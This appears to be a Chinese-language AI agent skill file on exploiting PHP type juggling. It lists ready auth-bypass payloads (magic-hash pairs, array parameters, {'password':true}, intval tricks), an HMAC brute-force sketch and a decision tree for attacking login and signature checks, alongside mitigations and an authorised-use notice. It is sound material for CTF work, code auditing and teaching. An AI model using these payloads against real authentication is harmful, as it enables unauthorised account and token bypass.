---
name: type-juggling
description: >-
  PHP 类型混淆与弱比较（`==`）绕过。当认证、HMAC/签名校验或令牌验证使用宽松相等、数值强制转换或非严格类型的哈希比较时使用——常见于遗留 PHP 代码与 CTF 风格代码路径。
---

# SKILL：PHP 类型混淆 — 弱比较与魔术哈希绕过

> **AI 加载指令**：PHP `==` 强制转换、魔术哈希（`0e…`）、HMAC/哈希宽松校验、错误类型产生的 NULL，以及 CTF 风格的 `strcmp` / `json_decode` / `intval` 技巧。采用严格路由：先确定危险点（`==` 对比 `hash_equals`）、PHP 主版本，以及两个操作数是否都由攻击者控制。路由说明：遇到 PHP 登录/签名逻辑，或类似 `md5($_GET['x'])==md5($_GET['y'])` 的代码时，先使用本技能；如果已经使用 `hash_equals`/`===`，此路径通常不适用。

## 0. 快速开始

**首轮目标**：通过强制类型转换证明服务器分支会把不相等的密钥/令牌判为相等，而不是猜测真实密码。

### 首轮 payload（认证 / 令牌形态）

```text
password[]=x
password=
0
0e12345
240610708
QNKCDZO
true
[]
{"password":true}
admin%00
```

### 最小 PHP 探针（本地或实验环境中的 `php -r`）

```php
<?php
// Loose compare probes — run in target PHP major version if possible
var_dump('0e123' == '0e999');
var_dump('123a' == 123);
var_dump(md5('240610708') == md5('QNKCDZO'));
```

### 路由提示

| 线索 | 下一步 |
|---|---|
| 源码使用 `==` 比较密码、令牌或 HMAC 值 | 转到第 1-3 节 |
| `md5($a) == md5($b)` 或宽松的 `sha1` 比较 | 第 2 节 魔术哈希 |
| `hash_hmac(...) != '0'` 或与 `"0"` 比较 | 第 3 节 |
| `strcmp`、`json_decode(..., true)`、`intval` | 第 5 节 |

---

## 1. 宽松比较（`==`）— 真值表与版本差异

除非对密钥使用 `===` 或 `hash_equals()`，否则 PHP 在比较操作数时会进行类型转换。

### 1.1 核心示例（字符串 vs 数字）

| 表达式 | 结果 | 机制（简述） |
|---|---|---|
| `'0010e2' == '1e3'` | **true** | 两个字符串看起来都是数字 → 按 **浮点数** 比较；两者都解析为 **1000.0**（不是零——常见的考试陷阱；真正的“两者都为零”见下一行） |
| `'0e462097431906509019562988736854' == '0e830400451993494058024219903391'` | **true** | 两者都以科学计数法解析为 **0.0** |
| `'123a' == 123` | **true** | 字符串转 int 在第一个非数字字符处停止 → `123` |
| `'abc' == 0` | **true**（PHP **7.x 及更早**） | 非数字字符串与 int 比较 → 字符串变为 `0` |
| `'' == 0` | **true** | 空字符串 → `0` |
| `'' == false` | **true** | 二者在宽松规则下都是“假值” |
| `false == NULL` | **true** | 宽松相等 |
| `0 == false` | **true** | 宽松相等 |
| `'' == 0 == false == NULL` | **true**（链式） | 在 `==` 下每对相邻值都为 **true**（`''==0`、`0==false`、`false==NULL`）——经典的“假值”链 |
| `'0' == false` | **true** | 字符串 `'0'` 是**唯一**与布尔 false 宽松比较为真的非空字符串 |
| `'php' == 0` | **false**（PHP **8+**） | PHP 8：非数字字符串**不再**等于 `0` |

### 1.2 PHP 5 vs 7 vs 8（高价值差异）

| 主题 | PHP 5.x / 7.x（典型） | PHP 8.0+ |
|---|---|---|
| `0 == "foo"` | **true**（字符串 → 0） | **false** |
| `"123a"` 的字符串转数字 | 在旧版本中，对 `(int)` / 数值比较的许多 `==` 路径仍会截断 | 数值字符串同理；**非数值**字符串与 int 的比较按上方修正处理 |
| `md5([])` / `sha1([])` | 旧式写法中可能警告 / 表现为 `NULL` | 错误类型会抛 **TypeError**——除非错误处理将其归为 NULL，否则经典的 `[]` 技巧失效 |

**测试要点**：始终从响应头、`X-Powered-By` 或指纹中确认 **PHP 版本**；在 PHP 7 上有效的 payload 在 PHP 8 上可能失败。

### 1.3 安全替代方案（防御 / 验证）

```php
hash_equals((string)$expected, (string)$actual);  // timing-safe, strict string
// or
$expected === $actual;
```

---

## 2. 魔术哈希（`0e…` + 仅数字）

当两侧都是**看似十六进制的哈希字符串**且匹配 `^0e[0-9]+$` 时，PHP 会把它们当作**科学计数法浮点数** → 值为 **0.0**。于是即使摘要字符串不同，`md5(A) == md5(B)` 也为 **true**。

### 2.1 参考表（MD5 / SHA-1 及更长算法）

| 算法 | 示例输入 | 摘要（以 `0e` 开头 + 全为十进制数字） |
|---|---|---|
| **MD5** | `240610708` | `0e462097431906509019562988736854` |
| **MD5** | `QNKCDZO` | `0e830400451993494058024219903391` |
| **SHA-1** | `10932435112` | `0e07766915004133176347055865026311692244` |
| **SHA-224** | *(暴力破解 / 预计算)* | 示例形式：`0e` + 仅十进制数字 → 与另一个此类字符串进行 `==` 比较为真 |
| **SHA-256** | *(暴力破解 / 预计算)* | 同样模式：只有匹配 `^0e\d+$` 的字符串才会在 `==` 下相等 |

**原理**：`md5('240610708') == md5('QNKCDZO')` → 两侧都匹配 `^0e[0-9]+$` → 都被解释为 **0.0 == 0.0** → **true**。

### 2.2 代码中的利用模式

```php
if (md5($_GET['a']) == md5($_GET['b']) && $_GET['a'] != $_GET['b']) {
    // intended: different strings, same md5 (impossible for md5)
    // actual: two different strings whose *digests* are magic hashes
}
```

### 2.3 Payload 草案（配对搜索）

```text
?a=240610708&b=QNKCDZO
```

对于 SHA-224/256，将其视为**搜索问题**：暴力枚举输入，直到摘要匹配 `^0e\d+$`；再配成两个不同的输入。哈希越长越困难；上述 MD5/SHA1 示例是常见的教学用例。

---

## 3. HMAC 绕过（与 `"0"` 或 `0` 的宽松比较）

如果逻辑对一个常量使用了**宽松**不等式：

```php
if (hash_hmac('md5', $data, $key) != '0') { /* ok */ }
// or == 0, == false with string "0e...", etc.
```

暴力枚举 **`$data`**（如时间戳、nonce、计数器），直到 `hash_hmac` 输出匹配 **`^0e[0-9]+$`**（针对 MD5 输出）或满足代码特定的宽松规则——随后该哈希可能等于 `0`，或在 `==` 下等于另一个魔术摘要。

### 示例（数值型消息的 MD5 风格 `0e` 摘要）

| 概念 | 示例 |
|---|---|
| 消息类型 | Unix 时间戳、递增 id、毫秒时钟 |
| 时间戳暴力破解模式 | 教程有时引用 `1539805986` → `0e772967136366835494939987377058` 作为**魔术哈希风格**示例；但在标准 PHP 中 **`md5('1539805986')` 并不会产生该摘要**——请使用其思路（扫描时间戳 / 计数器，直到输出匹配 `^0e[0-9]+$`），并且**务必用目标代码中确切的函数 + key 进行验证**。 |
| 目标 | 找到一个 `$data`，使 `hash_hmac('md5', $data, $key)` 匹配 `^0e[0-9]+$` |
| 备注 | 即使不知道 `$key`，只要算法/输出可从 oracle 观察，仍可暴力尝试 **`$data`**；CTF 中通常会泄露或固定 key |

```text
# Conceptual: try many timestamps
for t in range(T0, T1):
    if re.fullmatch(r'0e\d+', hmac_md5(str(t), key)):
        use t
```

**缓解措施**：使用 `hash_equals($mac, $expected)` + 固定长度的十六进制/二进制编码；绝不要将 HMAC 与裸 `"0"` 比较。

---

## 4. NULL 类型混淆（数组与类型错误）

无效类型会使参与比较的一侧得到 **`NULL`**；与另一个 `NULL` 或经转换的值做宽松比较可能通过。

| 调用 | 典型 PHP 7/8 行为 |
|---|---|
| `md5([])` | PHP 8：**TypeError**；旧版本：警告 / 跨版本不可靠 |
| `sha1([])` | 同上 |
| **思路** | 如果错误处理器或自定义包装器将失败转为 **`NULL`**，那么 `NULL == NULL` 或 `NULL == sha1("x")`（当另一侧也为 NULL 时）会成立 |

```php
// CTF / broken code mental model:
@sha1($_GET['x']) == @sha1($_GET['y']);  // if both error to NULL → true
```

**实战审计**：留意 **`@`**、自定义 `try/catch` 中把哈希设为 `null`，或把用户输入传给了要求字符串的参数。

---

## 5. CTF 模式

### 5.1 使用数组调用 `strcmp` / `strcasecmp`

```php
strcmp([], "password");  // NULL in PHP 7/8 (invalid args)
// NULL == 0  → true in loose compare if code does:
if (strcmp($_GET['p'], $secret) == 0)
```

Payload：

```text
?p[]=1
```

### 5.2 `intval` 绕过

```php
// Hex: base 0 lets PHP interpret 0x prefix (version-dependent; always verify)
intval("0x1A", 0);   // → 26

// Octal: leading 0 can be parsed as octal with base 0
intval("010", 0);  // → 8 (classic teaching example; confirm on target PHP)

// Scientific notation: intval() alone stops at 'e'; cast via float first
intval((float) "1e2"); // → 100
```

```text
?id=0x1A
?id=010
?id=1e2
```

### 5.3 `json_decode` + `true` 用于关联数组认证

```json
{"password": true}
```

```php
$j = json_decode($input, true);
if ($j['password'] == $stored_string) // true == "nonempty" often true — see PHP loose rules
```

### 5.4 `is_numeric` + 宽松比较

```php
is_numeric("0e12345");  // true
"0e12345" == 0;         // true (scientific notation → 0.0)
```

### 5.5 反序列化 + 魔术属性

将用户输入反序列化为对象，使其 `__toString` 或属性流入 `md5($obj)` 或宽松比较——在属性中组合**魔术哈希**字符串（CTF）。留意 `unserialize($_…)` 附近对哈希做 `==` 比较的代码。

---

## 6. 决策树

```text
                         +------------------+
                         | PHP loose compare|
                         | or hash == hash? |
                         +--------+---------+
                                  |
                    +-------------+-------------+
                    |                           |
             +------v------+             +------v------+
             | Uses === or |             | Uses == or   |
             | hash_equals |             | strcmp == 0  |
             +------+------+             +------+-------+
                    |                           |
               STOP (likely)              +-----v-----+
                                          | Operand   |
                                          | types?    |
                                          +-----+-----+
                           +--------------+---+--------------+
                           |              |                  |
                    +------v------+ +-----v-----+    +-------v--------+
                    | Both numeric| | One int & |    | Hash digests   |
                    | strings 0e… | | one string|    | both 0e\d+ ?   |
                    +------+------+ +-----+-----+    +-------+--------+
                           |              |                  |
                      MAGIC HASH    STRING/INT           MAGIC HASH
                      COLLISION     JUGGLING             (md5/sha1/…)
                           |              |                  |
                           +------+-------+------------------+
                                  |
                           +------v------+
                           | HMAC / MAC  |
                           | vs "0"      |
                           +------+------+
                                  |
                           brute $data
                           for 0e… digest
                                  |
                           +------v------+
                           | Arrays /    |
                           | json true / |
                           | strcmp([])  |
                           +-------------+
```

### 工具参考

| 工具 | 用途 |
|---|---|
| 本地 `php` CLI | 复现目标主版本的 `==` 行为 |
| 静态代码审计 | 在加密输出上 grep `==`、`!=`；找出缺失 `hash_equals` 之处 |
| CTF 框架 | 魔术哈希与 `0e` 搜索的 payload 生成器 |

---

**安全与范围**：仅用于**已授权**目标（CTF、实验环境、书面许可）。本技能解释用于防御与评估的**语言语义**——并非无授权攻击系统的许可。
